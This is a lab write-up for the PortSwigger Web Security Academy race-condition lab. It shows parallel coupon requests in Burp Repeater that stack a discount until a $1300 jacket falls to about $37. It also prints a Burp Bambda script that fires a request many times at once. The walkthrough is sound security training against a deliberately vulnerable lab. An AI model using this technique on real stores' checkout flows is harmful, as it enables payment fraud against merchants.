---
title: "Race Conditions that Bypass Limits | PortSwigger"
description: >-
  Race Conditions that Bypass Limits notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: stopwatch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Race Conditions that Bypass Limits

### Limit Overrun Race Conditions

{% embed URL="https://portswigger.net/web-security/race-conditions/lab-race-conditions-limit-overrun" %}

The purchase stream contains a **race condition** that allows you to obtain a **unexpected price** at the time of payment.

#### Objective

Buy successfully the **Lightweight L33t Leather Jacket**.

#### Data / Prerequisites

* Credentials: `wiener:peter`
* Discount code (20%): `PROMO20`
* Credit available: **$50**

<figure><img src="../../.gitbook/assets/{944C81AC-4354-4BC2-8DE1-F965C756CC1A}.png" alt=""><figcaption></figcaption></figure>

* Cost of jacket: **$1300**

<figure><img src="../../.gitbook/assets/{E59C4756-54D8-443B-A799-75A464062A67}.png" alt=""><figcaption></figcaption></figure>

### Behavior observation

1. Add the jacket to the basket.
2. Apply the `PROMO20` coupon.
3. If you try to apply the coupon for a second time, the application answers: **Coupon already applied**.

<figure><img src="../../.gitbook/assets/{F3777B3E-48EE-4557-B9BC-429A5151C008}.png" alt="" width="563"><figcaption></figcaption></figure>

The coupon application query looks like this (form URL-encoded):

```bash
csrf=7QYFGBaACc8P5YOfUHR4S85oo95uA0Vb&coupon=PROMO20
```

### Manual Exploitation (Burp Repeater)

1. Send the application request to **Repeater**.
2. Create a **group** in Repeater.

<figure><img src="../../.gitbook/assets/{7930725F-7452-4FEB-9AE5-5A3B6689234F}.png" alt="" width="563"><figcaption></figcaption></figure>

* Duplicate the request tab /~20 times (**Duplicate tab**).

<figure><img src="../../.gitbook/assets/{584C98C5-87B5-4093-BA1A-FDFF28468AC2}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{5D6306B5-1BEB-4008-BB05-D50E1309FFB1}.png" alt=""><figcaption></figcaption></figure>

Send requests **in parallel**.

<figure><img src="../../.gitbook/assets/{E6CDA436-5E4B-491A-ACA0-74973BB14353}.png" alt=""><figcaption></figcaption></figure>

The result is that most requests are **validated**, and the total becomes **/~37**, which allows you to purchase despite the original price ($1300) and the limited credit.

<figure><img src="../../.gitbook/assets/{BF3732E3-06D8-4A81-B5B6-2190386B9AC9}.png" alt=""><figcaption></figcaption></figure>

### Automated Exploitation (Burp Suite Pro Custom Action)

The lab recommends using **Trigger race conditions** (Burp Suite Professional) via a **Custom action**.

{% embed URL="https://github.com/PortSwigger/bambdas/blob/main/CustomAction/ProbeForRaceCondition.bambda" %}

#### 1) Add Script (Bambda Library)

Go to **Extensions → Bambda library** and add:

* **id**: `eb57d5bd-33e2-4a8c-bf51-bc81bd26613a`
* **name**: `Probe for race condition`
* **function**: `CUSTOM_ACTION`
* **location**: `REPEATER`

```javascript
id: eb57d5bd-33e2-4a8c-bf51-bc81bd26613a
name: Probe for race condition
function: CUSTOM_ACTION
location: REPEATER
source: |+
  /**
  * Repeats the request 10 times to trigger race conditions or request smuggling, using the single-packet attack for HTTP/2, and last-byte synchronisation for HTTP/1
  *
  * @author James Kettle
  **/
  int NUMBER_OF_REQUESTS = 10;
  var reqs = new ArrayList<HttpRequest>();
  for (int i = 0; i < NUMBER_OF_REQUESTS; i++) {
      reqs.add(requestResponse.request());
  }

  var responses = api().http().sendRequests(reqs);
  var codes = responses.stream().map(HttpRequestResponse::response).map(HttpResponse::statusCode).toList();
  logging().logToOutput(codes);
```

<figure><img src="../../.gitbook/assets/{69D346CD-E49B-46B1-8F5F-11E850ED3E03}.png" alt=""><figcaption></figcaption></figure>

#### 2) Launch from Repeater

1. In Repeater: **Custom action** → add from  samples.

<figure><img src="../../.gitbook/assets/{668FF286-DE9E-4B8E-BAFC-3EDBE64C17AA}.png" alt="" width="548"><figcaption></figcaption></figure>

* Load custom action created.

<figure><img src="../../.gitbook/assets/{C0F85A68-691D-45D2-B99A-C14886278A6A}.png" alt=""><figcaption></figcaption></figure>

Test with **30 requests**.

we see **status codes** (for 30 shipments) and we can trigger the race condition more easily

<figure><img src="../../.gitbook/assets/{4BB4F25E-E949-44D6-9EE7-C487F778830E}.png" alt=""><figcaption></figcaption></figure>
